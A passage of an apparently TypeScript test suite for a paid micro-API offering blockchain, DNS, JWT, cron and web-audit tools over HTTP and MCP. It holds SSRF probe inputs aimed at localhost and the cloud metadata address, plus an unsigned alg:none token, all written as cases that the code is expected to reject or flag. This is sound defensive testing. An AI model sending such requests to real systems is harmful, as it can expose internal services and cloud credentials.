                blockNumber: "0x17d7840",
                from: fromAddr,
                to: usdcAddr,
                nonce: "0x5",
                value: "0x0",
                gas: "0x186a0",
                input: "0xa9059cbb" + "0".repeat(128),
              },
            }),
            { status: 200 }
          );
        }
        if (body.method === "eth_getTransactionReceipt") {
          return new Response(
            JSON.stringify({
              jsonrpc: "2.0",
              id: 1,
              result: {
                status: "0x1",
                blockNumber: "0x17d7840",
                gasUsed: "0xc350",
                effectiveGasPrice: "0x4c4b40",
                logs: [
                  {
                    address: usdcAddr,
                    topics: [
                      "0xddf252ad1be2c89b69c2b068fc378daa952ba7f163c4a11628f55a4df523b3ef",
                      "0x000000000000000000000000" + fromAddr.slice(2),
                      "0x000000000000000000000000" + toAddr.slice(2),
                    ],
                    data: "0x00000000000000000000000000000000000000000000000000000000000007d0", // 2000 = 0.002 USDC
                    logIndex: "0x0",
                  },
                ],
              },
            }),
            { status: 200 }
          );
        }
      }
      throw new Error(`Unexpected fetch: ${url}`);
    }) as typeof fetch;

    const ok = await app.request(
      `http://localhost/api/base-tx-decode?txHash=${hash}`,
      { headers: { "PAYMENT-SIGNATURE": makeFakePaymentSignature("5000") } },
      TEST_ENV
    );
    expect(ok.status).toBe(200);
    const data = (await ok.json()) as any;
    expect(data.status).toBe("success");
    expect(data.methodName).toBe("transfer(address,uint256)");
    expect(data.erc20Events).toHaveLength(1);
    expect(data.erc20Events[0].tokenSymbol).toBe("USDC");
    expect(data.erc20Events[0].amountFormatted).toBe("0.002");

    const notFound = await app.request(
      `http://localhost/api/base-tx-decode?txHash=${missingHash}`,
      { headers: { "PAYMENT-SIGNATURE": makeFakePaymentSignature("5000") } },
      TEST_ENV
    );
    expect(notFound.status).toBe(404);

    const badHash = await app.request(
      "http://localhost/api/base-tx-decode?txHash=0x123",
      { headers: { "PAYMENT-SIGNATURE": makeFakePaymentSignature("5000") } },
      TEST_ENV
    );
    expect(badHash.status).toBe(400);
  });

  // --- 17. ens-resolve ---
  it("GET /api/ens-resolve resolves .eth and .base.eth names and rejects bad input", async () => {
    globalThis.fetch = vi.fn(async (input: RequestInfo | URL) => {
      const url = String(input);
      if (url.endsWith("/verify")) return new Response(JSON.stringify({ isValid: true }), { status: 200 });
      if (url.endsWith("/settle")) return new Response(JSON.stringify({ success: true, transaction: "0xens" }), { status: 200 });
      if (url.includes("api.ensideas.com/ens/resolve/jesse.base.eth")) {
        return new Response(
          JSON.stringify({
            address: "0x2211d1D0020DAEA8039E46Cf1367962070d77DA9",
            name: "jesse.base.eth",
            displayName: "jesse.base.eth",
            avatar: "https://metadata.ens.domains/mainnet/avatar/jesse.base.eth",
          }),
          { status: 200 }
        );
      }
      throw new Error(`Unexpected fetch: ${url}`);
    }) as typeof fetch;

    const ok = await app.request(
      "http://localhost/api/ens-resolve?query=jesse.base.eth",
      { headers: { "PAYMENT-SIGNATURE": makeFakePaymentSignature("3000") } },
      TEST_ENV
    );
    expect(ok.status).toBe(200);
    const data = (await ok.json()) as any;
    expect(data.resolved).toBe(true);
    expect(data.network).toBe("base");
    expect(data.address).toBe("0x2211d1D0020DAEA8039E46Cf1367962070d77DA9");

    const bad = await app.request(
      "http://localhost/api/ens-resolve?query=not_valid!",
      { headers: { "PAYMENT-SIGNATURE": makeFakePaymentSignature("3000") } },
      TEST_ENV
    );
    expect(bad.status).toBe(400);
  });

  // --- 18. domain-intel ---
  it("GET /api/domain-intel combines DoH + direct RDAP and degrades gracefully on RDAP 429", async () => {
    globalThis.fetch = vi.fn(async (input: RequestInfo | URL) => {
      const url = String(input);
      if (url.endsWith("/verify")) return new Response(JSON.stringify({ isValid: true }), { status: 200 });
      if (url.endsWith("/settle")) return new Response(JSON.stringify({ success: true, transaction: "0xdom" }), { status: 200 });
      if (url.includes("cloudflare-dns.com")) {
        if (url.includes("type=A&") || url.endsWith("type=A")) {
          return new Response(JSON.stringify({ AD: true, Answer: [{ type: 1, data: "104.16.132.229" }] }), { status: 200 });
        }
        if (url.includes("_dmarc.")) {
          return new Response(JSON.stringify({ Answer: [{ type: 16, data: '"v=DMARC1; p=reject;"' }] }), { status: 200 });
        }
        if (url.includes("type=TXT")) {
          return new Response(JSON.stringify({ Answer: [{ type: 16, data: '"v=spf1 include:_spf.example.com -all"' }] }), { status: 200 });
        }
        return new Response(JSON.stringify({ Answer: [] }), { status: 200 });
      }
      if (url.includes("rdap.verisign.com/com/v1/domain/cloudflare.com")) {
        return new Response(
          JSON.stringify({
            status: ["client delete prohibited"],
            events: [
              { eventAction: "registration", eventDate: "2009-02-17T22:07:54Z" },
              { eventAction: "expiration", eventDate: "2033-02-17T22:07:54Z" },
            ],
            entities: [{ roles: ["registrar"], vcardArray: ["vcard", [["fn", {}, "text", "Cloudflare, Inc."]]] }],
          }),
          { status: 200 }
        );
      }
      if (url.includes("rdap.verisign.com/com/v1/domain/ratelimited.com")) {
        return new Response("Too Many Requests", { status: 429 });
      }
      throw new Error(`Unexpected fetch: ${url}`);
    }) as typeof fetch;

    const ok = await app.request(
      "http://localhost/api/domain-intel?domain=https://cloudflare.com/path",
      { headers: { "PAYMENT-SIGNATURE": makeFakePaymentSignature("8000") } },
      TEST_ENV
    );
    expect(ok.status).toBe(200);
    const data = (await ok.json()) as any;
    expect(data.domain).toBe("cloudflare.com");
    expect(data.dns.dnssecValidated).toBe(true);
    expect(data.emailAuth.score).toBe(100);
    expect(data.rdapAvailable).toBe(true);
    expect(data.rdap.registrar).toBe("Cloudflare, Inc.");
    expect(data.rdap.ageDays).toBeGreaterThan(3000);

    const degraded = await app.request(
      "http://localhost/api/domain-intel?domain=ratelimited.com",
      { headers: { "PAYMENT-SIGNATURE": makeFakePaymentSignature("8000") } },
      TEST_ENV
    );
    expect(degraded.status).toBe(200);
    const degData = (await degraded.json()) as any;
    expect(degData.rdapAvailable).toBe(false);
    expect(degData.emailAuth.hasSpf).toBe(true);
  });

  // --- 19. jwt-inspect ---
  it("jwt-inspect: decodes JWT, flags alg:none & missing exp, and works via POST /api/jwt-inspect", async () => {
    const b64u = (obj: unknown) =>
      btoa(JSON.stringify(obj)).replace(/\+/g, "-").replace(/\//g, "_").replace(/=+$/, "");
    const goodToken = `${b64u({ alg: "RS256", typ: "JWT" })}.${b64u({
      iss: "auth.example.com",
      sub: "user_1",
      aud: "api",
      exp: Math.floor(Date.now() / 1000) + 3600,
    })}.fakesig`;
    const good = inspectJwt({ token: goodToken });
    expect(good.securityScore).toBe(100);
    expect(good.grade).toBe("A");
    expect(good.signatureVerified).toBe(false);
    expect(good.timing.isExpired).toBe(false);

    const badToken = `${b64u({ alg: "none" })}.${b64u({ sub: "admin", password: "123" })}.`;
    const bad = inspectJwt({ token: badToken });
    expect(bad.securityScore).toBeLessThan(30);
    expect(bad.findings.some((f) => f.code === "alg_none")).toBe(true);
    expect(bad.findings.some((f) => f.code === "sensitive_payload_keys")).toBe(true);

    globalThis.fetch = vi.fn(async (input: RequestInfo | URL) => {
      const url = String(input);
      if (url.endsWith("/verify")) return new Response(JSON.stringify({ isValid: true }), { status: 200 });
      if (url.endsWith("/settle")) return new Response(JSON.stringify({ success: true, transaction: "0xjwt" }), { status: 200 });
      throw new Error(`Unexpected fetch: ${url}`);
    }) as typeof fetch;

    const postRes = await app.request(
      "http://localhost/api/jwt-inspect",
      {
        method: "POST",
        headers: {
          "Content-Type": "application/json",
          "PAYMENT-SIGNATURE": makeFakePaymentSignature("2000"),
        },
        body: JSON.stringify({ token: `Bearer ${goodToken}` }),
      },
      TEST_ENV
    );
    expect(postRes.status).toBe(200);
    const postData = (await postRes.json()) as any;
    expect(postData.grade).toBe("A");

    const badRes = await app.request(
      "http://localhost/api/jwt-inspect",
      {
        method: "POST",
        headers: {
          "Content-Type": "application/json",
          "PAYMENT-SIGNATURE": makeFakePaymentSignature("2000"),
        },
        body: JSON.stringify({ token: "not-a-jwt" }),
      },
      TEST_ENV
    );
    expect(badRes.status).toBe(400);
  });

  // --- 20. cron-explain ---
  it("cron-explain: explains schedule, flags high-frequency, and computes exact UTC next runs", async () => {
    const res = explainCron({
      expression: "0 9 * * MON-FRI",
      count: 3,
      from: "2026-12-23T08:00:00.000Z", // Wednesday
    });
    expect(res.description).toBe("At 09:00 UTC, Monday through Friday");
    expect(res.highFrequencyWarning).toBe(false);
    expect(res.nextRunsUtc).toEqual([
      "2026-12-23T09:00:00.000Z",
      "2026-12-24T09:00:00.000Z",
      "2026-12-25T09:00:00.000Z",
    ]);

    const hi = explainCron({ expression: "* * * * *", count: 2, from: "2026-12-23T08:00:00.000Z" });
    expect(hi.highFrequencyWarning).toBe(true);
    expect(hi.nextRunsUtc).toEqual([
      "2026-12-23T08:01:00.000Z",
      "2026-12-23T08:02:00.000Z",
    ]);

    globalThis.fetch = vi.fn(async (input: RequestInfo | URL) => {
      const url = String(input);
      if (url.endsWith("/verify")) return new Response(JSON.stringify({ isValid: true }), { status: 200 });
      if (url.endsWith("/settle")) return new Response(JSON.stringify({ success: true, transaction: "0xcrn" }), { status: 200 });
      throw new Error(`Unexpected fetch: ${url}`);
    }) as typeof fetch;

    const httpRes = await app.request(
      "http://localhost/api/cron-explain?expression=0%209%20*%20*%201-5&count=2&from=2026-12-23T08:00:00.000Z",
      { headers: { "PAYMENT-SIGNATURE": makeFakePaymentSignature("2000") } },
      TEST_ENV
    );
    expect(httpRes.status).toBe(200);
    const httpData = (await httpRes.json()) as any;
    expect(httpData.nextRunsUtc).toHaveLength(2);

    const mcpRes = await app.request(
      "http://localhost/mcp",
      {
        method: "POST",
        headers: {
          "Content-Type": "application/json",
          "PAYMENT-SIGNATURE": makeFakePaymentSignature("2000"),
        },
        body: JSON.stringify({
          jsonrpc: "2.0",
          id: 202,
          method: "tools/call",
          params: { name: "explain_cron", arguments: { expression: "@daily", count: 2, from: "2026-12-23T08:00:00.000Z" } },
        }),
      },
      TEST_ENV
    );
    expect(mcpRes.status).toBe(200);
    const mcpData = (await mcpRes.json()) as any;
    expect(mcpData.result.structuredContent.normalizedExpression).toBe("0 0 * * *");
    expect(mcpData.result.structuredContent.nextRunsUtc).toEqual([
      "2026-12-24T00:00:00.000Z",
      "2026-12-25T00:00:00.000Z",
    ]);
  });
});


describe("XMA-7: base-balances, http-probe, HTML landing page & sitemap.xml (22 tools)", () => {
  const originalFetch = globalThis.fetch;

  afterEach(() => {
    globalThis.fetch = originalFetch;
  });

  it("GET / returns sleek dark-mode HTML (<10 KB) for Accept: text/html, and JSON for ?format=json or default", async () => {
    const htmlRes = await app.request(
      "http://localhost/",
      { headers: { Accept: "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8" } },
      TEST_ENV
    );
    expect(htmlRes.status).toBe(200);
    expect(htmlRes.headers.get("content-type")).toContain("text/html");
    const html = await htmlRes.text();
    expect(html.length).toBeLessThan(10_240);
    expect(html).toContain("Pay-Per-Request Micro-API");
    expect(html).toContain("mcpServers");
    expect(html).toContain("/api/base-balances");
    expect(html).toContain("/api/http-probe");
    expect(html).toContain("check_base_balances");
    expect(html).toContain("probe_http_endpoint");
    expect(html).toContain("x402scan");
    expect(html).toContain("settled.tools");

    // ?format=json overrides Accept: text/html
    const jsonOverride = await app.request(
      "http://localhost/?format=json",
      { headers: { Accept: "text/html" } },
      TEST_ENV
    );
    expect(jsonOverride.status).toBe(200);
    expect(jsonOverride.headers.get("content-type")).toContain("application/json");
    const data = (await jsonOverride.json()) as any;
    expect(data.endpoints).toHaveLength(44); // 43 paid + /mcp
  });

  it("GET /sitemap.xml and /robots.txt expose discovery URLs", async () => {
    const [smRes, rbRes] = await Promise.all([
      app.request("http://localhost/sitemap.xml", {}, TEST_ENV),
      app.request("http://localhost/robots.txt", {}, TEST_ENV),
    ]);
    expect(smRes.status).toBe(200);
    expect(smRes.headers.get("content-type")).toContain("application/xml");
    const xml = await smRes.text();
    expect(xml).toContain("<loc>http://localhost/</loc>");
    expect(xml).toContain("<loc>http://localhost/llms.txt</loc>");
    expect(xml).toContain("<loc>http://localhost/openapi.json</loc>");
    expect(xml).toContain("<loc>http://localhost/.well-known/x402</loc>");

    const robots = await rbRes.text();
    expect(robots).toContain("Sitemap: http://localhost/sitemap.xml");
  });

  it("GET /api/base-balances and /api/http-probe return 402 with correct amounts without payment", async () => {
    const [r1, r2] = await Promise.all([
      app.request("http://localhost/api/base-balances?address=0x0c6ebca299ffee8114cdbf896aebdda376027df8", {}, TEST_ENV),
      app.request("http://localhost/api/http-probe?url=https://example.com", {}, TEST_ENV),
    ]);
    expect(r1.status).toBe(402);
    expect(decodeBase64Json<PaymentRequired>(r1.headers.get("PAYMENT-REQUIRED")!).accepts[0].amount).toBe("4000");
    expect(r2.status).toBe(402);
    expect(decodeBase64Json<PaymentRequired>(r2.headers.get("PAYMENT-REQUIRED")!).accepts[0].amount).toBe("3000");
  });

  it("GET /api/base-balances returns batched Base balances with USD values and readiness flags", async () => {
    globalThis.fetch = vi.fn(async (input: RequestInfo | URL) => {
      const url = String(input);
      if (url.endsWith("/verify")) return new Response(JSON.stringify({ isValid: true }), { status: 200 });
      if (url.endsWith("/settle")) return new Response(JSON.stringify({ success: true, transaction: "0xbb1" }), { status: 200 });
      if (url.includes("mainnet.base.org")) {
        return new Response(
          JSON.stringify([
            { jsonrpc: "2.0", id: 1, result: "0x2386f26fc10000" }, // 0.01 ETH
            { jsonrpc: "2.0", id: 2, result: "0x" + (5_000_000).toString(16).padStart(64, "0") }, // 5 USDC
            { jsonrpc: "2.0", id: 3, result: "0x0" }, // WETH
            { jsonrpc: "2.0", id: 4, result: "0x" + (100_000).toString(16).padStart(64, "0") }, // 0.001 cbBTC
            { jsonrpc: "2.0", id: 5, result: "0x0" }, // DAI
            { jsonrpc: "2.0", id: 6, result: "0x0" }, // USDbC
          ]),
          { status: 200, headers: { "Content-Type": "application/json" } }
        );
      }
      if (url.includes("ETH-USD")) {
        return new Response(JSON.stringify({ data: { amount: "2000.00" } }), { status: 200 });
      }
      if (url.includes("BTC-USD")) {
        return new Response(JSON.stringify({ data: { amount: "90000.00" } }), { status: 200 });
      }
      throw new Error(`Unexpected fetch: ${url}`);
    }) as typeof fetch;

    const res = await app.request(
      "http://localhost/api/base-balances?address=0x0c6ebca299ffee8114cdbf896aebdda376027df8",
      { headers: { "PAYMENT-SIGNATURE": makeFakePaymentSignature("4000") } },
      TEST_ENV
    );
    expect(res.status).toBe(200);
    const data = (await res.json()) as any;
    expect(data.network).toBe("base");
    expect(data.chainId).toBe(8453);
    expect(data.balances).toHaveLength(6);
    expect(data.hasGasForTx).toBe(true);
    expect(data.hasUsdcForX402).toBe(true);
    expect(data.nonZeroCount).toBe(3);
    // 0.01*2000 (20) + 5 (5) + 0.001*90000 (90) = 115
    expect(data.totalUsd).toBe(115);

    // Invalid address -> 400
    const bad = await app.request(
      "http://localhost/api/base-balances?address=not-valid",
      { headers: { "PAYMENT-SIGNATURE": makeFakePaymentSignature("4000") } },
      TEST_ENV
    );
    expect(bad.status).toBe(400);
  });

  it("GET /api/http-probe follows redirects safely, detects CORS/rate-limit/x402, and blocks SSRF", async () => {
    globalThis.fetch = vi.fn(async (input: RequestInfo | URL) => {
      const url = String(input);
      if (url.endsWith("/verify")) return new Response(JSON.stringify({ isValid: true }), { status: 200 });
      if (url.endsWith("/settle")) return new Response(JSON.stringify({ success: true, transaction: "0xhp1" }), { status: 200 });
      if (url === "http://example.com/") {
        return new Response(null, { status: 301, headers: { Location: "https://example.com/api" } });
      }
      if (url === "https://example.com/api") {
        return new Response(null, {
          status: 402,
          headers: {
            "content-type": "application/json",
            server: "cloudflare",
            "access-control-allow-origin": "*",
            "x-ratelimit-limit": "100",
            "x-ratelimit-remaining": "99",
            "cache-control": "no-store",
            "payment-required": "eyJ2ZXJzaW9uIjoyfQ==",
          },
        });
      }
      throw new Error(`Unexpected fetch: ${url}`);
    }) as typeof fetch;

    const res = await app.request(
      "http://localhost/api/http-probe?url=http://example.com&method=HEAD",
      { headers: { "PAYMENT-SIGNATURE": makeFakePaymentSignature("3000") } },
      TEST_ENV
    );
    expect(res.status).toBe(200);
    const data = (await res.json()) as any;
    expect(data.finalUrl).toBe("https://example.com/api");
    expect(data.method).toBe("HEAD");
    expect(data.status).toBe(402);
    expect(data.ok).toBe(false);
    expect(data.redirectCount).toBe(1);
    expect(data.redirectChain).toHaveLength(1);
    expect(data.cors.accessControlAllowOrigin).toBe("*");
    expect(data.rateLimit).toMatchObject({ limit: "100", remaining: "99" });
    expect(data.cacheControl).toBe("no-store");
    expect(data.x402Detected).toBe(true);
    expect(data.https).toBe(true);

    // SSRF blocked -> 400
    const ssrfRes = await app.request(
      "http://localhost/api/http-probe?url=http://127.0.0.1/admin",
      { headers: { "PAYMENT-SIGNATURE": makeFakePaymentSignature("3000") } },
      TEST_ENV
    );
    expect(ssrfRes.status).toBe(400);
  });

  it("MCP tools/list exposes 22 tools including check_base_balances and probe_http_endpoint", async () => {
    const res = await app.request(
      "http://localhost/mcp",
      {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ jsonrpc: "2.0", id: 22, method: "tools/list" }),
      },
      TEST_ENV
    );
    expect(res.status).toBe(200);
    const data = (await res.json()) as any;
    expect(data.result.tools).toHaveLength(43);
    const names = data.result.tools.map((t: any) => t.name);
    expect(names).toContain("check_base_balances");
    expect(names).toContain("probe_http_endpoint");
  });
});

describe("XMA-8: email-auth & ai-readiness (24 tools)", () => {
  it("GET /api/email-auth returns 402 with valid x402 v2 PAYMENT-REQUIRED ($0.010)", async () => {
    const res = await app.request("http://localhost/api/email-auth?domain=github.com", {}, TEST_ENV);
    expect(res.status).toBe(402);
    const header = res.headers.get("PAYMENT-REQUIRED");
    expect(header).toBeTruthy();
    const decoded = JSON.parse(atob(header!));
    expect(decoded.x402Version).toBe(2);
    expect(decoded.accepts[0].amount).toBe("10000");
    expect(decoded.accepts[0].network).toBe("eip155:8453");
  });

  it("GET /api/email-auth audits MX, SPF, DMARC, DKIM, MTA-STS, TLS-RPT, BIMI and validates input", async () => {
    globalThis.fetch = vi.fn(async (input: RequestInfo | URL) => {
      const url = String(input);
      if (url.includes("/verify")) {
        return new Response(JSON.stringify({ isValid: true, payer: "0xabc" }), { status: 200 });
      }
      if (url.includes("/settle")) {
        return new Response(JSON.stringify({ success: true, transaction: "0xtx_email" }), { status: 200 });
      }
      if (url.startsWith("https://cloudflare-dns.com/dns-query")) {
        const u = new URL(url);
        const name = u.searchParams.get("name") || "";
        const type = u.searchParams.get("type") || "";
        if (name === "example.org" && type === "MX") {
          return new Response(JSON.stringify({ Status: 0, Answer: [{ name, type: 15, TTL: 300, data: "1 aspmx.l.google.com." }] }));
        }
        if (name === "example.org" && type === "TXT") {
          return new Response(JSON.stringify({ Status: 0, Answer: [{ name, type: 16, TTL: 300, data: '"v=spf1 include:_spf.google.com -all"' }] }));
        }
        if (name === "_spf.google.com" && type === "TXT") {
          return new Response(JSON.stringify({ Status: 0, Answer: [{ name, type: 16, TTL: 300, data: '"v=spf1 include:_netblocks.google.com ~all"' }] }));
        }
        if (name === "_dmarc.example.org" && type === "TXT") {
          return new Response(JSON.stringify({ Status: 0, Answer: [{ name, type: 16, TTL: 300, data: '"v=DMARC1; p=reject; pct=100; rua=mailto:dmarc@example.org"' }] }));
        }
        if (name === "google._domainkey.example.org" && type === "TXT") {
          return new Response(JSON.stringify({ Status: 0, Answer: [{ name, type: 16, TTL: 300, data: '"v=DKIM1; k=rsa; p=MIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8A"' }] }));
        }
        if (name === "_mta-sts.example.org" && type === "TXT") {
          return new Response(JSON.stringify({ Status: 0, Answer: [{ name, type: 16, TTL: 300, data: '"v=STSv1; id=20261224"' }] }));
        }
        if (name === "_smtp._tls.example.org" && type === "TXT") {
          return new Response(JSON.stringify({ Status: 0, Answer: [{ name, type: 16, TTL: 300, data: '"v=TLSRPTv1; rua=mailto:tls@example.org"' }] }));
        }
        if (name === "default._bimi.example.org" && type === "TXT") {
          return new Response(JSON.stringify({ Status: 0, Answer: [{ name, type: 16, TTL: 300, data: '"v=BIMI1; l=https://example.org/logo.svg"' }] }));
        }
        return new Response(JSON.stringify({ Status: 3 }));
      }
      throw new Error(`Unexpected fetch: ${url}`);
    }) as typeof fetch;

    const res = await app.request(
      "http://localhost/api/email-auth?domain=example.org",
      { headers: { "PAYMENT-SIGNATURE": makeFakePaymentSignature("10000") } },
      TEST_ENV
    );
    expect(res.status).toBe(200);
    const data = (await res.json()) as any;
    expect(data.domain).toBe("example.org");
    expect(data.score).toBe(100);
    expect(data.grade).toBe("A+");
    expect(data.spoofingRisk).toBe("low");
    expect(data.mx.provider).toBe("Google Workspace");
    expect(data.spf.allPolicy).toBe("hardfail");
    expect(data.spf.estimatedTotalLookups).toBe(2);
    expect(data.dmarc.policy).toBe("reject");
    expect(data.dkim.detected).toBe(true);
    expect(data.dkim.foundSelectors[0].selector).toBe("google");
    expect(data.mtaSts.present).toBe(true);
    expect(data.tlsRpt.present).toBe(true);
    expect(data.bimi.present).toBe(true);

    // Invalid domain -> 400
    const badRes = await app.request(
      "http://localhost/api/email-auth?domain=not_a_domain",
      { headers: { "PAYMENT-SIGNATURE": makeFakePaymentSignature("10000") } },
      TEST_ENV
    );
    expect(badRes.status).toBe(400);
  });

  it("GET /api/ai-readiness returns 402 with valid x402 v2 PAYMENT-REQUIRED ($0.012)", async () => {
    const res = await app.request("http://localhost/api/ai-readiness?url=https://example.com", {}, TEST_ENV);
    expect(res.status).toBe(402);
    const header = res.headers.get("PAYMENT-REQUIRED");
    expect(header).toBeTruthy();
    const decoded = JSON.parse(atob(header!));
    expect(decoded.x402Version).toBe(2);
    expect(decoded.accepts[0].amount).toBe("12000");
  });

  it("GET /api/ai-readiness parses robots.txt AI crawlers, llms.txt, x402, JSON-LD and blocks SSRF", async () => {
    globalThis.fetch = vi.fn(async (input: RequestInfo | URL) => {
      const url = String(input);
      if (url.includes("/verify")) {
        return new Response(JSON.stringify({ isValid: true, payer: "0xabc" }), { status: 200 });
      }
      if (url.includes("/settle")) {
        return new Response(JSON.stringify({ success: true, transaction: "0xtx_ai" }), { status: 200 });
      }
      if (url === "https://example.com/robots.txt") {
        return new Response(
          "User-agent: *\nAllow: /\nUser-agent: CCBot\nDisallow: /\nSitemap: https://example.com/sitemap.xml\n",
          { status: 200, headers: { "content-type": "text/plain" } }
        );
      }
      if (url === "https://example.com/llms.txt") {
        return new Response("# Example Docs\n\n## API\n- [Guide](https://example.com/guide)\n", {
          status: 200,
          headers: { "content-type": "text/plain" },
        });
      }
      if (url === "https://example.com/llms-full.txt") {
        return new Response("Not Found", { status: 404 });
      }
      if (url === "https://example.com/sitemap.xml") {
        return new Response('<?xml version="1.0"?><urlset><url><loc>https://example.com/</loc></url></urlset>', {
          status: 200,
          headers: { "content-type": "application/xml" },
        });
      }
      if (url === "https://example.com/.well-known/x402") {
        return new Response(JSON.stringify({ version: 1, resources: ["https://example.com/api/md"] }), {
          status: 200,
          headers: { "content-type": "application/json" },
        });
      }
      if (url === "https://example.com/.well-known/agent.json") {
        return new Response("Not Found", { status: 404 });
      }
      if (url === "https://example.com/") {
        return new Response(
          '<!doctype html><html><head><title>Example AI</title><meta name="description" content="AI ready"/><link rel="canonical" href="https://example.com/"/><meta property="og:title" content="Example AI"/><script type="application/ld+json">{"@context":"https://schema.org","@type":"WebSite"}</script></head><body><main><h1>Example</h1></main></body></html>',
          { status: 200, headers: { "content-type": "text/html" } }
        );
      }
      throw new Error(`Unexpected fetch: ${url}`);
    }) as typeof fetch;

    const res = await app.request(
      "http://localhost/api/ai-readiness?url=https://example.com",
      { headers: { "PAYMENT-SIGNATURE": makeFakePaymentSignature("12000") } },
      TEST_ENV
    );
    expect(res.status).toBe(200);
    const data = (await res.json()) as any;
    expect(data.aiReadinessScore).toBe(95);
    expect(data.grade).toBe("A+");
    expect(data.robots.crawlers.GPTBot.policy).toBe("allowed");
    expect(data.robots.crawlers.CCBot.policy).toBe("disallowed");
    expect(data.robots.crawlers.CCBot.explicit).toBe(true);
    expect(data.llmsTxt.present).toBe(true);
    expect(data.llmsTxt.title).toBe("Example Docs");
    expect(data.llmsTxt.linkCount).toBe(1);
    expect(data.agentProtocols.x402.present).toBe(true);
    expect(data.agentProtocols.x402.resourceCount).toBe(1);
    expect(data.page.jsonLdTypes).toContain("WebSite");

    // SSRF blocked -> 400
    const ssrfRes = await app.request(
      "http://localhost/api/ai-readiness?url=http://169.254.169.254/latest/meta-data/",
      { headers: { "PAYMENT-SIGNATURE": makeFakePaymentSignature("12000") } },
      TEST_ENV
    );
    expect(ssrfRes.status).toBe(400);
  });

  it("MCP tools/list exposes 24 tools including audit_email_auth and audit_ai_readiness", async () => {
    const res = await app.request(
      "http://localhost/mcp",
      {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ jsonrpc: "2.0", id: 24, method: "tools/list" }),
      },
      TEST_ENV
    );
    expect(res.status).toBe(200);
    const data = (await res.json()) as any;
    expect(data.result.tools).toHaveLength(43);
    const names = data.result.tools.map((t: any) => t.name);
    expect(names).toContain("audit_email_auth");
    expect(names).toContain("audit_ai_readiness");
  });

  it("MCP tools/call audit_email_auth returns 402 without payment and 200 with payment", async () => {
    const unpaid = await app.request(
      "http://localhost/mcp",
      {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          jsonrpc: "2.0",
          id: 25,
          method: "tools/call",
          params: { name: "audit_email_auth", arguments: { domain: "example.org" } },
        }),
      },
      TEST_ENV
    );
    expect(unpaid.status).toBe(402);

    globalThis.fetch = vi.fn(async (input: RequestInfo | URL) => {
      const url = String(input);
      if (url.includes("/verify")) return new Response(JSON.stringify({ isValid: true, payer: "0xabc" }));
      if (url.includes("/settle")) return new Response(JSON.stringify({ success: true, transaction: "0xtx_mcp" }));
      if (url.startsWith("https://cloudflare-dns.com/dns-query")) return new Response(JSON.stringify({ Status: 3 }));
      throw new Error(`Unexpected fetch: ${url}`);
    }) as typeof fetch;

    const paid = await app.request(
      "http://localhost/mcp",
      {
        method: "POST",
        headers: {
          "Content-Type": "application/json",
          "PAYMENT-SIGNATURE": makeFakePaymentSignature("10000"),
        },
        body: JSON.stringify({
          jsonrpc: "2.0",
          id: 26,
          method: "tools/call",
          params: { name: "audit_email_auth", arguments: { domain: "example.org" } },
        }),
      },
      TEST_ENV
    );
    expect(paid.status).toBe(200);
    const data = (await paid.json()) as any;
    expect(data.result.structuredContent.domain).toBe("example.org");
    expect(data.result.structuredContent.spoofingRisk).toBe("critical");
  });
});

describe("A2A agent card, x402-audit & chain-tvl (26 tools, v1.6.0)", () => {
  const originalFetch = globalThis.fetch;

  afterEach(() => {
    globalThis.fetch = originalFetch;
    vi.restoreAllMocks();
  });

  it("GET /.well-known/agent.json returns valid A2A Agent Card with 26 skills", async () => {
    const res = await app.request("http://localhost/.well-known/agent.json", {}, TEST_ENV);
    expect(res.status).toBe(200);
    expect(res.headers.get("content-type")).toContain("application/json");
    const card = (await res.json()) as any;
    expect(card.name).toBe("Agent Utils x402 API & MCP");
    expect(card.version).toBe("2.4.0");
    expect(card.protocolVersion).toBe("0.2.0");
    expect(card.url).toBe("http://localhost");
    expect(card.capabilities).toEqual({
      streaming: false,
      pushNotifications: false,
      stateTransitionHistory: false,
    });
    expect(card.authentication.schemes).toContain("x402-v2-base-usdc");
    expect(card.mcp).toEqual({ transport: "streamable-http", url: "http://localhost/mcp" });
    expect(card.payment.protocol).toBe("x402");
    expect(card.payment.version).toBe(2);
    expect(card.payment.network).toBe("eip155:8453");
    expect(card.payment.payTo).toBe(TEST_ENV.PAY_TO_ADDRESS);
    expect(card.skills).toHaveLength(43);
    const ids = card.skills.map((s: any) => s.id);
    expect(ids).toContain("audit_x402_endpoint");
    expect(ids).toContain("get_chain_tvl");
  });

  it("Discovery endpoints reference /.well-known/agent.json and expose 26 tools / v1.6.0", async () => {
    const [rootJsonRes, rootHtmlRes, llmsRes, robotsRes, sitemapRes, oaRes, wkRes, initRes] = await Promise.all([
      app.request("http://localhost/?format=json", {}, TEST_ENV),
      app.request("http://localhost/", { headers: { Accept: "text/html" } }, TEST_ENV),
      app.request("http://localhost/llms.txt", {}, TEST_ENV),
      app.request("http://localhost/robots.txt", {}, TEST_ENV),
      app.request("http://localhost/sitemap.xml", {}, TEST_ENV),
      app.request("http://localhost/openapi.json", {}, TEST_ENV),
      app.request("http://localhost/.well-known/x402", {}, TEST_ENV),
      app.request(
        "http://localhost/mcp",
        {
          method: "POST",
          headers: { "Content-Type": "application/json" },
          body: JSON.stringify({ jsonrpc: "2.0", id: 1, method: "initialize" }),
        },
        TEST_ENV
      ),
    ]);

    const rootJson = (await rootJsonRes.json()) as any;
    expect(rootJson.agentCard).toBe("/.well-known/agent.json");
    expect(rootJson.endpoints).toHaveLength(44);

    const rootHtml = await rootHtmlRes.text();
    expect(rootHtml).toContain("/.well-known/agent.json");
    expect(rootHtml).toContain("43 Tools");

    const llms = await llmsRes.text();
    expect(llms).toContain("/.well-known/agent.json");
    expect(llms).toContain("/api/x402-audit");
    expect(llms).toContain("/api/chain-tvl");

    const robots = await robotsRes.text();
    expect(robots).toContain("/.well-known/agent.json");

    const sitemap = await sitemapRes.text();
    expect(sitemap).toContain("/.well-known/agent.json");

    const oa = (await oaRes.json()) as any;
    expect(oa.info.version).toBe("2.4.0");
    expect(Object.keys(oa.paths)).toHaveLength(43);

    const wk = (await wkRes.json()) as any;
    expect(wk.resources).toHaveLength(43);

    const init = (await initRes.json()) as any;
    expect(init.result.serverInfo.version).toBe("2.4.0");
  });

  it("GET /api/x402-audit returns 402 without payment ($0.012 / 12000)", async () => {
    const res = await app.request(
